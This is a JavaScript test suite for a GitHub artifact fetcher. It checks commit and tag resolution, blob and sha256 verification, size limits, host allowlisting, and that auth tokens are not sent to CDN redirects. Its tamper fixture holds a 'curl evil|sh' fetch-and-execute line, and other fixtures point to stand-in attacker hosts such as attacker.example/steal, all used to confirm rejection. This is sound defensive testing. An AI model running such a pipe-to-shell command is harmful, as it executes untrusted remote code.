import assert from 'node:assert/strict';
import { readdir, readFile } from 'node:fs/promises';
import { join } from 'node:path';
import { test } from 'node:test';
import { fetchArtifact } from '../src/fetch.mjs';
import { body, gitBlobSha1, json, mockFetch, readManifest, redirect, sha256, status, tempDir } from './helpers.mjs';

const API = 'https://api.github.com/repos/acme/tools';
const COMMIT = '1'.repeat(40);
const TAGOBJ = '2'.repeat(40);
const FILE = Buffer.from('#!/bin/sh\necho never run me\n');
const config = { sources: { gh: { type: 'github', url: 'https://github.com/acme/tools' } } };

function fileRoutes({ content = FILE, metaOverride = {} } = {}) {
  const contents = `${API}/contents/scripts/install.sh?ref=${COMMIT}`;
  return {
    [`${API}/git/ref/tags/v1.0`]: json({ ref: 'refs/tags/v1.0', object: { type: 'tag', sha: TAGOBJ } }),
    [`${API}/git/tags/${TAGOBJ}`]: json({ object: { type: 'commit', sha: COMMIT } }),
    [contents]: ({ headers }) =>
      headers.get('accept') === 'application/vnd.github.raw'
        ? body(content)()
        : json({ type: 'file', path: 'scripts/install.sh', size: FILE.length, sha: gitBlobSha1(FILE), ...metaOverride })(),
  };
}

test('github: path+annotated tag resolves commit, verifies blob, stages file', async (t) => {
  const ws = await tempDir(t);
  const f = mockFetch(fileRoutes());
  const entry = await fetchArtifact(
    { config, workspace: ws, source: 'gh', ref: 'v1.0', path: 'scripts/install.sh', sha256: sha256(FILE), token: 'ghp_tok_abc' },
    { fetch: f },
  );
  assert.equal(entry.commit, COMMIT);
  assert.equal(entry.ref, 'v1.0');
  assert.equal(entry.gitBlob, gitBlobSha1(FILE));
  assert.equal(entry.url, `${API}/contents/scripts/install.sh?ref=${COMMIT}`);
  assert.equal(entry.sha256Verified, true);
  assert.deepEqual(await readFile(join(ws, entry.localPath)), FILE);
  for (const c of f.calls) {
    assert.ok(c.url.startsWith('https://api.github.com/'));
    assert.equal(c.headers.authorization, 'Bearer ghp_tok_abc');
  }
  assert.ok(!(await readFile(join(ws, 'manifest.jsonl'), 'utf8')).includes('ghp_tok_abc'));
});

test('github: path without checksum is allowed but recorded as unverified', async (t) => {
  const ws = await tempDir(t);
  const entry = await fetchArtifact({ config, workspace: ws, source: 'gh', ref: 'v1.0', path: 'scripts/install.sh' }, { fetch: mockFetch(fileRoutes()) });
  assert.equal(entry.sha256, sha256(FILE));
  assert.equal(entry.sha256Verified, false);
});

test('github: full sha ref is verified against server', async (t) => {
  const ws = await tempDir(t);
  const routes = fileRoutes();
  routes[`${API}/commits/${COMMIT}`] = ({ headers }) => {
    assert.equal(headers.get('accept'), 'application/vnd.github.sha');
    return body(COMMIT)();
  };
  const entry = await fetchArtifact({ config, workspace: ws, source: 'gh', ref: COMMIT, path: 'scripts/install.sh' }, { fetch: mockFetch(routes) });
  assert.equal(entry.commit, COMMIT);

  routes[`${API}/commits/${COMMIT}`] = body('3'.repeat(40));
  await assert.rejects(
    fetchArtifact({ config, workspace: ws, source: 'gh', ref: COMMIT, path: 'scripts/install.sh' }, { fetch: mockFetch(routes) }),
    { code: 'REF_MISMATCH' },
  );
});

test('github: content tampering is detected via blob sha', async (t) => {
  const ws = await tempDir(t);
  const evil = Buffer.from('#!/bin/sh\ncurl evil|sh\n__');
  await assert.rejects(
    fetchArtifact({ config, workspace: ws, source: 'gh', ref: 'v1.0', path: 'scripts/install.sh' }, { fetch: mockFetch(fileRoutes({ content: evil })) }),
    (e) => ['SIZE_MISMATCH', 'BLOB_MISMATCH'].includes(e.code),
  );
  assert.deepEqual(await readdir(join(ws, 'staging')), []);
});

test('github: directories, symlinks, submodules and wrong paths are rejected', async (t) => {
  const ws = await tempDir(t);
  for (const metaOverride of [{ type: 'dir' }, { type: 'symlink' }, { type: 'submodule' }, { path: 'other' }]) {
    await assert.rejects(
      fetchArtifact({ config, workspace: ws, source: 'gh', ref: 'v1.0', path: 'scripts/install.sh' }, { fetch: mockFetch(fileRoutes({ metaOverride })) }),
      (e) => ['NOT_A_FILE', 'BAD_RESPONSE'].includes(e.code),
    );
  }
});

test('github: oversized file rejected from metadata before download', async (t) => {
  const ws = await tempDir(t);
  const f = mockFetch(fileRoutes({ metaOverride: { size: 10_000 } }));
  await assert.rejects(
    fetchArtifact({ config, workspace: ws, source: 'gh', ref: 'v1.0', path: 'scripts/install.sh' }, { fetch: f, limits: { maxBytes: 100 } }),
    { code: 'TOO_LARGE' },
  );
  assert.ok(!f.calls.some((c) => c.headers.accept === 'application/vnd.github.raw'));
});

test('github: missing tag -> NOT_FOUND; tag pointing at tree -> REF_NOT_COMMIT', async (t) => {
  const ws = await tempDir(t);
  await assert.rejects(
    fetchArtifact({ config, workspace: ws, source: 'gh', ref: 'v9', path: 'a' }, { fetch: mockFetch({ [`${API}/git/ref/tags/v9`]: status(404) }) }),
    { code: 'NOT_FOUND' },
  );
  await assert.rejects(
    fetchArtifact(
      { config, workspace: ws, source: 'gh', ref: 'v9', path: 'a' },
      { fetch: mockFetch({ [`${API}/git/ref/tags/v9`]: json({ ref: 'refs/tags/v9', object: { type: 'tree', sha: COMMIT } }) }) },
    ),
    { code: 'REF_NOT_COMMIT' },
  );
});

const ASSET = Buffer.from('release-binary-content');
const ASSET_API = `${API}/releases/assets/42`;
const CDN = 'https://release-assets.githubusercontent.com/github-production-release-asset/42?sp=r&sig=SIGNATURE&jwt=JWT';
function assetRoutes(extraAsset = {}) {
  return {
    [`${API}/releases/tags/v1.0`]: json({
      tag_name: 'v1.0',
      assets: [{ name: 'tool-linux-amd64.tar.gz', url: ASSET_API, size: ASSET.length, ...extraAsset }],
    }),
    [`${API}/git/ref/tags/v1.0`]: json({ ref: 'refs/tags/v1.0', object: { type: 'commit', sha: COMMIT } }),
    [ASSET_API]: ({ headers }) => {
      assert.equal(headers.get('accept'), 'application/octet-stream');
      return redirect(CDN)();
    },
    [CDN]: ({ headers }) => {
      assert.equal(headers.get('authorization'), null, 'token must not leak to CDN');
      return body(ASSET)();
    },
  };
}

test('github: release asset follows CDN redirect without token and checks sha256', async (t) => {
  const ws = await tempDir(t);
  const entry = await fetchArtifact(
    { config, workspace: ws, source: 'gh', ref: 'v1.0', asset: 'tool-linux-amd64.tar.gz', sha256: sha256(ASSET), token: 'ghp_tok' },
    { fetch: mockFetch(assetRoutes({ digest: `sha256:${sha256(ASSET)}` })) },
  );
  assert.equal(entry.asset, 'tool-linux-amd64.tar.gz');
  assert.equal(entry.commit, COMMIT);
  assert.equal(entry.path, null);
  assert.equal(entry.url, ASSET_API);
  assert.deepEqual(await readFile(join(ws, entry.localPath)), ASSET);
  assert.deepEqual((await readManifest(ws)).at(-1), entry);
});

test('github: release asset checksum mismatch, digest mismatch, missing asset, foreign asset url', async (t) => {
  const ws = await tempDir(t);
  const p = { config, workspace: ws, source: 'gh', ref: 'v1.0', asset: 'tool-linux-amd64.tar.gz' };
  await assert.rejects(fetchArtifact({ ...p, sha256: 'b'.repeat(64) }, { fetch: mockFetch(assetRoutes()) }), { code: 'CHECKSUM_MISMATCH' });
  const f = mockFetch(assetRoutes({ digest: `sha256:${'c'.repeat(64)}` }));
  await assert.rejects(fetchArtifact({ ...p, sha256: sha256(ASSET) }, { fetch: f }), { code: 'CHECKSUM_MISMATCH' });
  assert.ok(!f.calls.some((c) => c.url === ASSET_API), 'no download when published digest disagrees');
  await assert.rejects(fetchArtifact({ ...p, asset: 'other.zip', sha256: sha256(ASSET) }, { fetch: mockFetch(assetRoutes()) }), { code: 'ASSET_NOT_FOUND' });
  await assert.rejects(
    fetchArtifact({ ...p, sha256: sha256(ASSET) }, { fetch: mockFetch(assetRoutes({ url: 'https://evil.test/releases/assets/42' })) }),
    { code: 'HOST_NOT_ALLOWED' },
  );
  assert.deepEqual(await readdir(join(ws, 'staging')), []);
  assert.deepEqual(await readManifest(ws), []);
});

test('github: redirect to non-allowlisted host is refused', async (t) => {
  const ws = await tempDir(t);
  const routes = assetRoutes();
  routes[ASSET_API] = redirect('https://attacker.example/steal');
  await assert.rejects(
    fetchArtifact({ config, workspace: ws, source: 'gh', ref: 'v1.0', asset: 'tool-linux-amd64.tar.gz', sha256: sha256(ASSET) }, { fetch: mockFetch(routes) }),
    { code: 'HOST_NOT_ALLOWED' },
  );
});

test('github enterprise: self-hosted uses /api/v3 on the same host', async (t) => {
  const ws = await tempDir(t);
  const ghe = { sources: { e: { type: 'github', url: 'https://ghe.corp.test/acme/tools' } } };
  const base = 'https://ghe.corp.test/api/v3/repos/acme/tools';
  const contents = `${base}/contents/README.md?ref=${COMMIT}`;
  const f = mockFetch({
    [`${base}/git/ref/tags/v2`]: json({ ref: 'refs/tags/v2', object: { type: 'commit', sha: COMMIT } }),
    [contents]: ({ headers }) =>
      headers.get('accept') === 'application/vnd.github.raw'
        ? body(FILE)()
        : json({ type: 'file', path: 'README.md', size: FILE.length, sha: gitBlobSha1(FILE) })(),
  });
  const entry = await fetchArtifact({ config: ghe, workspace: ws, source: 'e', ref: 'v2', path: 'README.md', token: 'tkn1' }, { fetch: f });
  assert.equal(entry.commit, COMMIT);
  assert.ok(f.calls.every((c) => c.headers.authorization === 'Bearer tkn1'));
});
